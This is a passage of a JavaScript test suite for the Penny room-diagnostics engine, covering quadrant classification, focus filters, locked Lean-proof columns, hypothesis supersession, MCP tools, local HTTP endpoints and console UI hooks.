      enter: false
    }).room;
    const dBR = Engine.computeRoomDiagnostics(state, rBR.id, { semantic_similarity: 0.92 });
    assert.strictEqual(dBR.quadrant, 'BOTTOM_RIGHT', `Expected BOTTOM_RIGHT, got ${dBR.quadrant} (X=${dBR.x_alignment_pct}, Y=${dBR.y_rigor_pct})`);
    assert.strictEqual(dBR.owner, 'PENNY');

    // 3. TOP_LEFT (Human Turn — low X alignment, high Y rigor)
    const rTL = Engine.create_fractal_room(state, {
      id: 'room-d28-tl',
      title: 'Unrelated Widget',
      parent_room_id: rootId,
      derived_from_id: rootId,
      node_goal: 'render banana chart color purple theme',
      intention: 'totally unrelated cosmetic preference animation theme',
      belief: 'Experimental UI experiment.',
      logic_contract: { if_inputs: ['palette'], do_action: 'style chart', then_outputs: ['theme'], unbound_ifs: [] },
      reason: 'Cosmetic experiment.',
      enter: false
    }).room;
    state.rooms[rTL.id].lean_verification = { status: 'VERIFIED', backend: 'lean4', exit_code: 0, lean_code: 'theorem t : True := trivial' };
    state.rooms[rTL.id].output_artifact = {
      filename: 'theme.js', language: 'javascript', code: 'const theme = "ok";',
      verified_conformance: { ok: true, assertions_run: 1 }
    };
    const dTL = Engine.computeRoomDiagnostics(state, rTL.id);
    assert.strictEqual(dTL.quadrant, 'TOP_LEFT', `Expected TOP_LEFT, got ${dTL.quadrant} (X=${dTL.x_alignment_pct}, Y=${dTL.y_rigor_pct})`);
    assert.strictEqual(dTL.owner, 'HUMAN');

    // 4. BOTTOM_LEFT (Raw Zone — low X, low Y)
    const rBL = Engine.create_fractal_room(state, {
      id: 'room-d28-bl',
      title: 'Random Scratchpad',
      parent_room_id: rootId,
      derived_from_id: rootId,
      node_goal: 'misc notes',
      intention: 'unformed brainstorm',
      belief: '',
      reason: 'Raw scratch.',
      enter: false
    }).room;
    state.rooms[rBL.id].reason = '';
    const dBL = Engine.computeRoomDiagnostics(state, rBL.id);
    assert.strictEqual(dBL.quadrant, 'BOTTOM_LEFT', `Expected BOTTOM_LEFT, got ${dBL.quadrant} (X=${dBL.x_alignment_pct}, Y=${dBL.y_rigor_pct})`);
    assert.strictEqual(dBL.owner, 'ZONE');
    assert.strictEqual(dBL.belief_persistence_pct, 0);
    assert.ok(dBL.entropy_pct >= 45, `Expected high entropy on raw ungrounded node, got ${dBL.entropy_pct}`);

    // Deterministic filters & STALE exclusion
    const rStale = Engine.create_fractal_room(state, {
      id: 'room-d28-stale', title: 'Old Draft', parent_room_id: rootId, derived_from_id: rootId, reason: 'Superseded draft.', enter: false
    }).room;
    Engine.mark_room_stale(state, rStale.id, { superseded_by_id: rTR.id, reason: 'Replaced by verified gate.', modified_by: 'human' });

    const allFocus = Engine.filterAndArrangeFocus(state, { project_id: 'proj-dec28', sort_by: 'focus_priority' });
    assert.strictEqual(allFocus.items.some(i => i.room_id === rStale.id), false, 'STALE rooms must be excluded by default');
    const pennyOnly = Engine.filterAndArrangeFocus(state, { project_id: 'proj-dec28', owner: 'PENNY' });
    assert.ok(pennyOnly.items.every(i => i.owner === 'PENNY'));
    const highEnt = Engine.filterAndArrangeFocus(state, { project_id: 'proj-dec28', min_entropy: 45, sort_by: 'entropy_desc' });
    assert.ok(highEnt.items.length >= 1 && highEnt.items.every(i => i.entropy_pct >= 45));
    const lowLean = Engine.filterAndArrangeFocus(state, { project_id: 'proj-dec28', max_metric: { metric: 'formal_proof_health_pct', threshold: 0 } });
    assert.ok(lowLean.items.every(i => i.metrics.formal_proof_health_pct === 0));

    // Zone prompt injection stays under MAX_ZONE_TOKENS
    Engine.enter_room(state, rTR.id);
    const assembled = Engine.assembleZonePromptPayload(state, { project_id: 'proj-dec28', userMessage: 'What should we fix next?' });
    assert.ok(assembled.prompt.includes('=== [6-METRIC EMOTION COMPARATOR & FOCUS FILTER] ==='));
    assert.ok(assembled.systemInstruction.includes('Locked Lean Column rule:'));
    assert.ok(assembled.receipt.zone_tokens_est <= Engine.MAX_ZONE_TOKENS, `Zone token budget exceeded: ${assembled.receipt.zone_tokens_est} > ${Engine.MAX_ZONE_TOKENS}`);

    // Natural-language Semantic Fidelity (boilerplate stripped) & focused Goal Containment against multi-pillar core_goal
    const mpProj = Engine.create_project(state, {
      id: 'proj-mp-goal',
      title: 'Multi-Pillar Core',
      core_goal: 'Enforce formal verification, Lean proof conformance, atomic storage, auth security, and diagnostics parity across the platform.',
      reason: 'Verify boilerplate-free semantic fidelity and sub-pillar goal containment.'
    });
    const mpRootId = mpProj.active_room_id;
    const steHuman = [
      'INPUT direct_ok : Bool AS "Direct installed Lean 4 toolchain exists"',
      'INPUT shim_ok : Bool AS "Fallback elan shim exists"',
      'OUTPUT located : Bool DEFAULT false AS "Lean 4 binary located"',
      'WHEN direct_ok = true OR shim_ok = true THEN located MUST BE true'
    ].join('\n');
    const rNl = Engine.create_fractal_room(state, {
      id: 'room-d28-nl-good',
      title: 'Lean Binary Discovery',
      parent_room_id: mpRootId,
      derived_from_id: mpRootId,
      node_goal: 'Enforce formal verification and Lean proof conformance',
      intention: 'Locate the Lean 4 binary when a direct installed Lean 4 toolchain exists or a fallback elan shim exists.',
      belief: 'Binary discovery must remain deterministic.',
      reason: 'Focused sub-pillar leaf.',
      modified_by: 'human',
      enter: false
    }).room;
    const nlCompiled = Engine.update_ste_column(state, rNl.id, steHuman, { modified_by: 'ste_compiler' });
    assert.strictEqual(nlCompiled.ok, true);
    state.rooms[rNl.id].lean_verification = {
      status: 'VERIFIED',
      backend: 'lean4',
      exit_code: 0,
      spec_hash: nlCompiled.spec_hash,
      lean_code: nlCompiled.lean_code
    };
    state.rooms[rNl.id].output_artifact = {
      filename: 'locate.js',
      language: 'javascript',
      code: 'function locate(direct_ok, shim_ok) { return Boolean(direct_ok || shim_ok); }',
      verified_conformance: { ok: true, assertions_run: 2 }
    };
    const dNl = Engine.computeRoomDiagnostics(state, rNl.id);
    assert.ok(dNl.metrics.semantic_fidelity_pct >= 75, `Expected natural-language semantic_fidelity_pct >= 75, got ${dNl.metrics.semantic_fidelity_pct}`);
    assert.ok(dNl.metrics.goal_gravity_pct >= 75, `Expected focused sub-pillar goal_gravity_pct >= 75, got ${dNl.metrics.goal_gravity_pct}`);
    assert.strictEqual(dNl.quadrant, 'TOP_RIGHT', `Expected TOP_RIGHT for ideal natural-language room, got ${dNl.quadrant} (X=${dNl.x_alignment_pct}, Y=${dNl.y_rigor_pct})`);

    const rNlOff = Engine.create_fractal_room(state, {
      id: 'room-d28-nl-off',
      title: 'Off Topic',
      parent_room_id: mpRootId,
      derived_from_id: mpRootId,
      node_goal: 'design banana purple wallpaper animation widget',
      intention: 'render unrelated cosmetic sticker animation theme',
      belief: 'Unrelated tangent.',
      reason: 'Tangent contrast check.',
      enter: false
    }).room;
    state.rooms[rNlOff.id].ste_spec = steHuman;
    state.rooms[rNlOff.id].lean_verification = {
      status: 'VERIFIED',
      backend: 'lean4',
      exit_code: 0,
      spec_hash: nlCompiled.spec_hash,
      lean_code: nlCompiled.lean_code
    };
    state.rooms[rNlOff.id].output_artifact = state.rooms[rNl.id].output_artifact;
    const dNlOff = Engine.computeRoomDiagnostics(state, rNlOff.id);
    assert.ok(dNlOff.metrics.semantic_fidelity_pct <= 25, `Expected unrelated intention semantic_fidelity_pct <= 25, got ${dNlOff.metrics.semantic_fidelity_pct}`);
    assert.ok(dNlOff.metrics.goal_gravity_pct < 50, `Expected unrelated tangent goal_gravity_pct < 50, got ${dNlOff.metrics.goal_gravity_pct}`);
    assert.strictEqual(dNlOff.quadrant, 'TOP_LEFT', `Expected TOP_LEFT for off-topic proven room, got ${dNlOff.quadrant}`);

    return `4 quadrants verified (TR/BR/TL/BL), NL sem=${dNl.metrics.semantic_fidelity_pct}%/goal=${dNl.metrics.goal_gravity_pct}%, STALE filtered, Zone tokens=${assembled.receipt.zone_tokens_est}`;
  });

  await s.runCheck('Locked Lean Column enforcement + Non-Monotonic Peircean Abduction & SUPERSEDES audit columns', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-lock', title: 'Locked Lean', reason: 'Verify Locked Lean Column.' });
    const r = Engine.create_fractal_room(state, {
      id: 'room-lock-1', title: 'Gate Node', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id,
      reason: 'Locked Lean test.', modified_by: 'human', enter: false
    }).room;

    // Direct lean_code rejected across update_room_notes, mutate_room_spec_and_lean(chat_ai), and update_ste_column
    const blk1 = Engine.update_room_notes(state, r.id, { lean_code: 'theorem cheat : True := trivial' });
    assert.strictEqual(blk1.ok, false);
    assert.strictEqual(blk1.code, Engine.ERROR_CODES.ERR_LOCKED_LEAN_COLUMN);

    const blk2 = Engine.mutate_room_spec_and_lean(state, r.id, { caller_role: 'chat_ai', lean_code: 'theorem cheat : True := trivial' });
    assert.strictEqual(blk2.ok, false);
    assert.strictEqual(blk2.code, Engine.ERROR_CODES.ERR_LOCKED_LEAN_COLUMN);

    const blk3 = Engine.update_ste_column(state, r.id, 'INPUT x : Bool\nOUTPUT y : Bool DEFAULT false\nWHEN x = true THEN y MUST BE true', { lean_code: 'theorem cheat : True := trivial' });
    assert.strictEqual(blk3.ok, false);
    assert.strictEqual(blk3.code, Engine.ERROR_CODES.ERR_LOCKED_LEAN_COLUMN);

    // Valid STE update compiles deterministically & updates audit columns
    const okSte = Engine.update_ste_column(state, r.id, 'INPUT x : Bool\nOUTPUT y : Bool DEFAULT false\nWHEN x = true THEN y MUST BE true', { modified_by: 'ste_compiler' });
    assert.strictEqual(okSte.ok, true);
    assert.strictEqual(okSte.compiled, true);
    assert.ok(okSte.lean_code.includes('theorem'));
    assert.strictEqual(state.rooms[r.id].modified_by, 'ste_compiler');

    // Peircean abduction + non-monotonic SUPERSEDES retraction
    const h1 = Engine.record_abductive_hypothesis(state, r.id, {
      hypothesis: 'Route A is fastest based on current telemetry.',
      weight: 0.7,
      reason: 'Observed lower latency on Route A.',
      modified_by: 'penny_ai'
    });
    assert.strictEqual(h1.ok, true);
    assert.strictEqual(h1.hypothesis.status, 'ACTIVE');

    const sup = Engine.supersede_hypothesis(state, r.id, h1.hypothesis.id, {
      new_hypothesis: 'Route B is safer after outage alert.',
      weight: 0.85,
      reason: 'Outage alert invalidated Route A premise.',
      modified_by: 'human'
    });
    assert.strictEqual(sup.ok, true);
    assert.strictEqual(sup.superseded_hypothesis.status, 'SUPERSEDED');
    assert.strictEqual(sup.superseded_hypothesis.weight, 0);
    assert.strictEqual(sup.superseded_hypothesis.superseded_by_id, sup.new_hypothesis.id);
    assert.strictEqual(state.rooms[r.id].abductive_hypotheses.length, 2, 'Immutable history must keep both hypotheses');
    assert.strictEqual(state.rooms[r.id].modified_by, 'human');
    assert.ok(state.rooms[r.id].audit_history.some(a => a.action === 'SUPERSEDES' && a.modified_by === 'human'));

    // Belief Persistence drops after retraction
    const dAfter = Engine.computeRoomDiagnostics(state, r.id);
    assert.ok(dAfter.belief_persistence_pct <= 85, `Expected Belief Persistence <=85% after SUPERSEDES, got ${dAfter.belief_persistence_pct}`);

    return 'Locked Lean Column + Peircean abduction SUPERSEDES + audit history verified';
  });

  await s.runCheck('Tightened benchmark gates (MCP entailment + static-aggregation STALE) + HTTP endpoints + Console HTML + Colab AST', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-dec28-'));
    const port = await getFreePort();
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, { PORT: String(port), PENNY_DATA_DIR: tmpDir, PENNY_DISABLE_CLOUD_WORKER: '1', PENNY_TEST_MODE: '1' }),
      stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true
    });
    const baseUrl = `http://127.0.0.1:${port}`;
    try {
      await waitForServerReady(baseUrl, 5000);
      const tokenPath = path.join(tmpDir, 'exocortex_local_token.txt');
      const localTok = fs.existsSync(tokenPath) ? fs.readFileSync(tokenPath, 'utf8').trim() : '';
      const mcpStateFile = path.join(tmpDir, 'exocortex_console.json');

      // MCP tests: entailment gate (non-monotonic vs deductive), STALE static aggregation guard, 3 new tools
      const mcpOut = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: [
          JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'penny_check_entailment', arguments: { premises: ['bird -> flies', 'tweety -> bird'], conclusion: 'tweety -> flies', source_text: 'Birds typically fly unless injured. Tweety is a bird.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_check_entailment', arguments: { premises: ['P -> Q', '!Q'], conclusion: '!P', source_text: 'If P then Q. Not Q. Therefore not P.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'penny_create_room', arguments: { id: 'room-m1', title: 'Old Fact', reason: 'Session 1 raw text.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'penny_create_room', arguments: { id: 'room-m2', title: 'New Fact', reason: 'Session 2 raw text.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'penny_mark_stale', arguments: { room_id: 'room-m1', superseded_by_id: 'room-m2', question_text: 'How many books did I buy in total?', reason: 'Should be gated out.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 6, method: 'tools/call', params: { name: 'penny_mark_stale', arguments: { room_id: 'room-m1', superseded_by_id: 'room-m2', question_text: 'Where do I currently live after moving?', reason: 'Real update.' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 7, method: 'tools/call', params: { name: 'penny_update_node_columns', arguments: { room_id: 'room-m2', lean_code: 'theorem cheat : True := trivial' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 8, method: 'tools/call', params: { name: 'penny_update_node_columns', arguments: { room_id: 'room-m2', intention: 'Keep updated address.', belief: 'Newer session wins.', modified_by: 'human' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 9, method: 'tools/call', params: { name: 'penny_record_abduction', arguments: { room_id: 'room-m2', action: 'add', hypothesis: 'User moved to Savannah.', weight: 0.8, reason: 'Session 2 hint.', modified_by: 'penny_ai' } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 10, method: 'tools/call', params: { name: 'penny_get_diagnostics', arguments: { room_id: 'room-m2' } } })
        ].join('\n') + '\n',
        env: Object.assign({}, process.env, { PENNY_STATE_FILE: mcpStateFile }),
        encoding: 'utf8', timeout: 30000, windowsHide: true
      });
      const mcpLines = String(mcpOut.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const parseMcp = (id) => {
        const msg = mcpLines.find(m => m.id === id);
        assert.ok(msg && msg.result, `Missing MCP response id=${id}`);
        return JSON.parse(msg.result.content[0].text);
      };

      const r1 = parseMcp(1);
      assert.strictEqual(r1.gated_out, true);
      assert.strictEqual(r1.code, Engine.ERROR_CODES.ERR_NON_MONOTONIC_DEFERRED);
      assert.strictEqual(r1.answer, 'DEFER_NON_MONOTONIC');

      const r2 = parseMcp(2);
      assert.strictEqual(r2.entailed, true);
      assert.strictEqual(r2.answer, 'YES');
      assert.strictEqual(r2.lean_verified, true, `Expected Lean 4 proof for modus tollens: ${JSON.stringify(r2)}`);

      const r5 = parseMcp(5);
      assert.strictEqual(r5.ok, false);
      assert.strictEqual(r5.gated_out, true);
      assert.strictEqual(r5.code, Engine.ERROR_CODES.ERR_STALE_STATIC_AGGREGATION_GUARD);

      const r6 = parseMcp(6);
      assert.strictEqual(r6.ok, true);

      const r7 = parseMcp(7);
      assert.strictEqual(r7.ok, false);
      assert.strictEqual(r7.code, Engine.ERROR_CODES.ERR_LOCKED_LEAN_COLUMN);

      const r8 = parseMcp(8);
      assert.strictEqual(r8.ok, true);
      assert.strictEqual(r8.diagnostics.modified_by, 'human');

      const r9 = parseMcp(9);
      assert.strictEqual(r9.ok, true);
      assert.strictEqual(r9.hypothesis.status, 'ACTIVE');

      const r10 = parseMcp(10);
      assert.strictEqual(r10.ok, true);
      assert.strictEqual(r10.room.active_hypotheses_count, 1);

      // HTTP routes: GET /api/console/diagnostics, POST /api/console/node-columns, POST /api/console/abduction
      const httpReq = (method, p, bodyObj) => new Promise((resolve, reject) => {
        const bodyStr = bodyObj ? JSON.stringify(bodyObj) : '';
        const headers = { Authorization: `LocalToken ${localTok}` };
        if (bodyObj) {
          headers['Content-Type'] = 'application/json';
          headers['Content-Length'] = Buffer.byteLength(bodyStr);
        }
        const req = http.request(new URL(`${baseUrl}${p}`), { method, headers, timeout: 10000 }, (resp) => {
          let raw = '';
          resp.on('data', c => { raw += c.toString(); });
          resp.on('end', () => resolve({ status: resp.statusCode, json: JSON.parse(raw || '{}') }));
        });
        req.on('error', reject);
        if (bodyStr) req.write(bodyStr);
        req.end();
      });

      const dGet = await httpReq('GET', '/api/console/diagnostics?sort_by=entropy_desc');
      assert.strictEqual(dGet.status, 200);
      assert.strictEqual(dGet.json.ok, true);
      assert.ok(dGet.json.summary && Array.isArray(dGet.json.items));

      const ncBad = await httpReq('POST', '/api/console/node-columns', { room_id: 'room-m2', lean_code: 'theorem x : True := trivial' });
      assert.strictEqual(ncBad.status, 400);
      assert.strictEqual(ncBad.json.code, Engine.ERROR_CODES.ERR_LOCKED_LEAN_COLUMN);

      const ncOk = await httpReq('POST', '/api/console/node-columns', { room_id: 'room-m2', node_goal: 'Maintain accurate current address.', modified_by: 'human' });
      assert.strictEqual(ncOk.status, 200);
      assert.strictEqual(ncOk.json.ok, true);

      const abdAdd = await httpReq('POST', '/api/console/abduction', { room_id: 'room-m2', action: 'add', hypothesis: 'Address updated in Q4.', weight: 0.7, modified_by: 'human' });
      assert.strictEqual(abdAdd.status, 200);
      assert.strictEqual(abdAdd.json.ok, true);

      // Console HTML hooks check
      const consoleHtml = fs.readFileSync(path.join(PROJECT_DIR, 'console.html'), 'utf8');
      assert.ok(consoleHtml.includes('id="console_diagnostics_panel"'));
      assert.ok(consoleHtml.includes('id="penny_diag_table"'));
      assert.ok(consoleHtml.includes('command="--sort"'));
      assert.ok(consoleHtml.includes('id="diag_sort_status"'));

      // Colab notebook JSON + Cell 4 Python AST check
      const nbPath = path.join(PROJECT_DIR, 'benchmarks', 'penny_colab_benchmarks.ipynb');
      const nb = JSON.parse(fs.readFileSync(nbPath, 'utf8'));
      const cell4 = (nb.cells[4].source || []).join('');
      assert.ok(cell4.includes('def _is_non_monotonic_logic_puzzle('));
      assert.ok(cell4.includes('def _classify_memory_query_mode('));
      assert.ok(cell4.includes('def penny_smart_logic_solver('));
      const pyCheck = spawnSync('python', ['-c', 'import ast, sys; ast.parse(sys.stdin.read())'], {
        input: cell4, encoding: 'utf8', timeout: 5000, windowsHide: true
      });
      const pyMissing = Boolean(pyCheck.error) || pyCheck.status === 9009 || /Python was not found/i.test(String(pyCheck.stderr || ''));
      if (pyMissing) {
        warnings.push({ name: 'python_ast_check', code: 'WARN_PYTHON_MISSING', message: 'Local Python not installed (Windows Store alias stub).' });
      } else {
        assert.strictEqual(pyCheck.status, 0, `Colab Cell 4 Python syntax error: ${pyCheck.stderr}`);
      }

      return 'MCP gates, HTTP routes, Console HTML hooks & Colab Cell 4 Python AST verified';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('Extended Emotion Pillar metrics (9) & 5 deterministic Emotion Lenses across engine, MCP, HTTP & Console UI', async () => {
    const state = Engine.createInitialConsoleState();
    const proj = Engine.create_project(state, {
      id: 'proj-lenses',
      title: 'Lens Core',
      core_goal: 'verify safety dispatch gate rules deterministically',
      reason: 'Verify 9 extended metrics and 5 Emotion Lenses.'
    });
    const rootId = proj.active_room_id;

    // Mark project root verified and give it a newer timestamp so child can be silently outdated
    state.rooms[rootId].state = 'VERIFIED_COLLAPSED';
    state.rooms[rootId].lean_verification = { status: 'VERIFIED', backend: 'lean4', exit_code: 0, lean_code: 'theorem r : True := trivial' };
    state.rooms[rootId].modified_by = 'human';
    state.rooms[rootId].audit_history = [{ ts: '2026-12-29T12:00:00.000Z', modified_by: 'human', action: 'verify', field: 'lean', summary: 'Verified root.' }];
    state.rooms[rootId].modified_at = '2026-12-29T12:00:00.000Z';
    state.rooms[rootId].updated_at = '2026-12-29T12:00:00.000Z';

    // Room A: high blast radius + active abductive hypothesis -> unproven_core & penny_ready
    const rA = Engine.create_fractal_room(state, {
      id: 'room-lens-core',
      title: 'Safety Gate Core',
      parent_room_id: rootId,
      derived_from_id: rootId,
      node_goal: 'verify safety dispatch gate rules deterministically',
      intention: 'verify safety dispatch gate rules allow block',
      belief: 'Core safety gate must block unsafe routes.',
      logic_contract: { if_inputs: ['safety_ok'], do_action: 'verify safety dispatch gate rules allow block', then_outputs: ['dispatch_gate'], unbound_ifs: ['safety_ok'] },
      reason: 'Core hub feeding leaves.',
      modified_by: 'penny_ai',
      enter: false
    }).room;
    Engine.record_abductive_hypothesis(state, rA.id, { hypothesis: 'Assume fail-closed timeout.', weight: 0.6, reason: 'No timeout telemetry yet.', modified_by: 'penny_ai' });
    state.rooms[rA.id].modified_at = '2026-12-29T11:00:00.000Z';
    state.rooms[rA.id].updated_at = '2026-12-29T11:00:00.000Z';
    state.rooms[rA.id].audit_history = [{ ts: '2026-12-29T11:00:00.000Z', modified_by: 'penny_ai', action: 'create', field: 'room', summary: 'AI created core.' }];

    // Room B: child of A -> silently_outdated (A updated later) & gives A blast radius >= 50%
    const rB = Engine.create_fractal_room(state, {
      id: 'room-lens-child1',
      title: 'Leaf Worker One',
      parent_room_id: rA.id,
      derived_from_id: rA.id,
      node_goal: 'execute safety dispatch gate worker one',
      reason: 'Child leaf 1.',
      modified_by: 'penny_ai',
      enter: false
    }).room;
    state.rooms[rB.id].modified_at = '2026-12-29T10:00:00.000Z';
    state.rooms[rB.id].updated_at = '2026-12-29T10:00:00.000Z';
    state.rooms[rB.id].audit_history = [{ ts: '2026-12-29T10:00:00.000Z', modified_by: 'penny_ai', action: 'create', field: 'room', summary: 'AI created leaf 1.' }];

    // Room C: child of B -> spinning_wheels (high churn, Lean 0%)
    const rC = Engine.create_fractal_room(state, {
      id: 'room-lens-churn',
      title: 'Thrashing Leaf',
      parent_room_id: rB.id,
      derived_from_id: rB.id,
      reason: 'Leaf stuck in edits.',
      modified_by: 'penny_ai',
      enter: false
    }).room;
    state.rooms[rC.id].audit_history = [
      { ts: '2026-12-29T12:10:00.000Z', modified_by: 'penny_ai', action: 'update', field: 'ste', summary: 'e1' },
      { ts: '2026-12-29T12:11:00.000Z', modified_by: 'penny_ai', action: 'SUPERSEDES', field: 'hyp', summary: 's1' },
      { ts: '2026-12-29T12:12:00.000Z', modified_by: 'penny_ai', action: 'SUPERSEDES', field: 'hyp', summary: 's2' },
      { ts: '2026-12-29T12:13:00.000Z', modified_by: 'penny_ai', action: 'update', field: 'ste', summary: 'e2' }
    ];
    state.rooms[rC.id].modified_at = '2026-12-29T12:13:00.000Z';
    state.rooms[rC.id].updated_at = '2026-12-29T12:13:00.000Z';

    // Check all 9 extended metrics exist & stay in 0..100
    const allRep = Engine.filterAndArrangeFocus(state, { project_id: 'proj-lenses' });
    const dA = allRep.items.find(i => i.room_id === rA.id);
    assert.ok(dA && dA.extended_metrics);
    for (const k of ['blast_radius_pct', 'upstream_readiness_pct', 'upstream_freshness_pct', 'human_signoff_pct', 'convergence_pct', 'abductive_uncertainty_pct', 'churn_pct', 'split_pressure_pct', 'build_readiness_pct']) {
      const v = dA.extended_metrics[k];
      assert.ok(Number.isFinite(v) && v >= 0 && v <= 100, `Metric ${k} out of bounds: ${v}`);
    }
    assert.ok(dA.blast_radius_pct >= 50, `Expected rA blast_radius_pct >= 50, got ${dA.blast_radius_pct}`);
    assert.strictEqual(dA.upstream_readiness_pct, 100);
    assert.strictEqual(dA.upstream_freshness_pct, 0, 'rA modified before verified root -> silently outdated');
    assert.strictEqual(dA.human_signoff_pct, 0);
    assert.strictEqual(dA.abductive_uncertainty_pct, 100);

    // Make rA high-X / low-Y via explicit semantic score check on lens filter
    const dC = allRep.items.find(i => i.room_id === rC.id);
    assert.ok(dC.churn_pct >= 60, `Expected rC churn_pct >= 60, got ${dC.churn_pct}`);

    // Test all 5 lenses
    const lNeedsHuman = Engine.filterAndArrangeFocus(state, { project_id: 'proj-lenses', lens: 'needs_human' });
    assert.ok(lNeedsHuman.items.some(i => i.room_id === rA.id));
    const lOutdated = Engine.filterAndArrangeFocus(state, { project_id: 'proj-lenses', lens: 'silently_outdated' });
    assert.ok(lOutdated.items.some(i => i.room_id === rA.id));
    assert.ok(lOutdated.items.some(i => i.room_id === rB.id));
    const lSpin = Engine.filterAndArrangeFocus(state, { project_id: 'proj-lenses', lens: 'spinning_wheels' });
    assert.ok(lSpin.items.some(i => i.room_id === rC.id));
    const lUnproven = Engine.filterAndArrangeFocus(state, { project_id: 'proj-lenses', lens: 'unproven_core' });
    assert.ok(lUnproven.items.some(i => i.room_id === rA.id));
    assert.ok(allRep.summary.lens_counts && allRep.summary.lens_counts.spinning_wheels >= 1);

    // Check penny_ready lens with a verified upstream + high-alignment unproven room
    state.rooms[rA.id].intention = 'do action verify safety dispatch gate rules allow block';
    state.rooms[rA.id].node_goal = 'verify safety dispatch gate rules deterministically';
    const dA2 = Engine.computeRoomDiagnostics(state, rA.id, { semantic_similarity: 0.95 });
    assert.strictEqual(dA2.owner, 'PENNY');
    assert.strictEqual(dA2.upstream_readiness_pct, 100);

    // Test MCP penny_get_diagnostics lens + HTTP GET /api/console/diagnostics?lens=...
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-lenses-'));
    const port = await getFreePort();
    const stateFile = path.join(tmpDir, 'exocortex_console.json');
    fs.writeFileSync(stateFile, JSON.stringify(state, null, 2));
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, { PORT: String(port), PENNY_DATA_DIR: tmpDir, PENNY_DISABLE_CLOUD_WORKER: '1', PENNY_TEST_MODE: '1' }),
      stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true
    });
    const baseUrl = `http://127.0.0.1:${port}`;
    try {
      await waitForServerReady(baseUrl, 5000);
      const tokenPath = path.join(tmpDir, 'exocortex_local_token.txt');
      const localTok = fs.existsSync(tokenPath) ? fs.readFileSync(tokenPath, 'utf8').trim() : '';

      const mcpOut = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'penny_get_diagnostics', arguments: { project_id: 'proj-lenses', lens: 'spinning_wheels', sort_by: 'churn_desc' } } }) + '\n',
        env: Object.assign({}, process.env, { PENNY_STATE_FILE: stateFile }),
        encoding: 'utf8', timeout: 15000, windowsHide: true
      });
      const mcpJson = JSON.parse(JSON.parse(String(mcpOut.stdout || '').trim()).result.content[0].text);
      assert.strictEqual(mcpJson.ok, true);
      assert.ok(mcpJson.items.some(i => i.room_id === rC.id));

      const httpJson = await new Promise((resolve, reject) => {
        const req = http.request(new URL(`${baseUrl}/api/console/diagnostics?project_id=proj-lenses&lens=silently_outdated`), {
          method: 'GET',
          headers: { Authorization: `LocalToken ${localTok}` },
          timeout: 10000
        }, (resp) => {
          let raw = '';
          resp.on('data', c => { raw += c.toString(); });
          resp.on('end', () => resolve({ status: resp.statusCode, json: JSON.parse(raw || '{}') }));
        });
        req.on('error', reject);
        req.end();
      });
      assert.strictEqual(httpJson.status, 200);
      assert.strictEqual(httpJson.json.ok, true);
      assert.ok(httpJson.json.items.some(i => i.room_id === rA.id));

      // Verify parent->child SUPPORTS back-edge from add_reason_backed_rule never poisons freshness or blast radius
      const cycState = Engine.createInitialConsoleState();
      const cycProj = Engine.create_project(cycState, { id: 'proj-cyc', title: 'Cycle Guard', reason: 'Verify SUPPORTS back-edge guard.' });
      const cycRoot = cycProj.active_room_id;
      const cycLeaf = Engine.create_fractal_room(cycState, {
        id: 'room-cyc-leaf', title: 'Cycle Leaf', parent_room_id: cycRoot, derived_from_id: cycRoot,
        reason: 'Child leaf with rule.', enter: false
      }).room;
      Engine.add_reason_backed_rule(cycState, cycLeaf.id, { directive: 'Follow parent gate.', reason: 'Root invariant.' });
      cycState.rooms[cycRoot].modified_at = '2026-12-29T10:00:00.000Z';
      cycState.rooms[cycRoot].updated_at = '2026-12-29T10:00:00.000Z';
      cycState.rooms[cycLeaf.id].modified_at = '2026-12-29T12:00:00.000Z';
      cycState.rooms[cycLeaf.id].updated_at = '2026-12-29T12:00:00.000Z';
      const cycRep = Engine.filterAndArrangeFocus(cycState, { project_id: 'proj-cyc' });
      const cycRootDiag = cycRep.items.find(i => i.room_id === cycRoot);
      const cycLeafDiag = cycRep.items.find(i => i.room_id === cycLeaf.id);
      assert.strictEqual(cycRootDiag.upstream_freshness_pct, 100, 'Parent must NOT look silently outdated due to child SUPPORTS edge');
      assert.strictEqual(cycLeafDiag.blast_radius_pct, 0, 'Leaf must NOT get 100% blast radius from child->parent SUPPORTS back-edge');

      // Verify Console HTML lens buttons + 4 new sortable columns
      const consoleHtml = fs.readFileSync(path.join(PROJECT_DIR, 'console.html'), 'utf8');
      for (const lk of ['penny_ready', 'needs_human', 'silently_outdated', 'spinning_wheels', 'unproven_core']) {
        assert.ok(consoleHtml.includes(`data-lens="${lk}"`), `Missing lens pill ${lk}`);
      }
      for (const col of ['Blast%', 'UpRdy%', 'Fresh%', 'Human%']) {
        assert.ok(consoleHtml.includes(`>${col}</button>`), `Missing column ${col}`);
      }

      return '9 extended metrics, 5 Emotion Lenses (engine/MCP/HTTP/UI) verified';
    } finally {
      try { srvProc.kill(); } catch (_) {}
